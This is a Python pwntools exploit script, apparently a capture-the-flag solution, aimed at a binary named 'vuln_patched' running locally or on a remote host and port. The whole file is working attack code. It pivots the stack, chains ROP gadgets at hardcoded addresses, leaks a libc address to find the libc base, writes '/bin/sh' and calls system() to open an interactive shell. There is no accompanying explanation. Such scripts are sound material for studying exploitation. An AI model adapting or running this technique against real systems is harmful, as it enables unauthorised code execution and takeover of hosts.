from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./vuln_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def se(_data):
    chall.send(_data)

def check():
    chall.interactive()
    exit()

def main():
    _stack = 0x404a00
    _get = 0x401205
    _sup_get = 0x401193
    _print = 0x401211
    _ret = 0x40115d + 1
    _pop_rbp = 0x40115d
    _target = 0x404020
    _add_rsp_ret = 0x401016
    payload = p(_target) * (0x20 >> 3)
    payload += p(_target + 0x20) + p(_get)
    se(payload)

    payload = p(_pop_rbp) + p(_target - 0x20) + p(_get)
    payload += p(_target + 0x800) + p(_get)
    payload += p(_pop_rbp) + p(_target - 0x8 + 0x20) + p(_ret) * (0x200 >> 3) + p(_print)
    pause()
    se(payload)

    chall.recvuntil(b'\xc0')
    libc.address = (int.from_bytes(chall.recv(5), 'little') << 8) + 0xc0 - 0x2045c0
    print(f"libc base: {hex(libc.address)}")
    payload = p(0) * (0x20 >> 3)
    payload += p(_target) + p(_get)
    pause()
    se(payload)

    payload = b'/bin/sh\x00' + p(0) + p(libc.sym['system']) + p(libc.address + 0x2045c0)
    pause()
    se(payload)
    check()

if __name__ == "__main__":
    main()
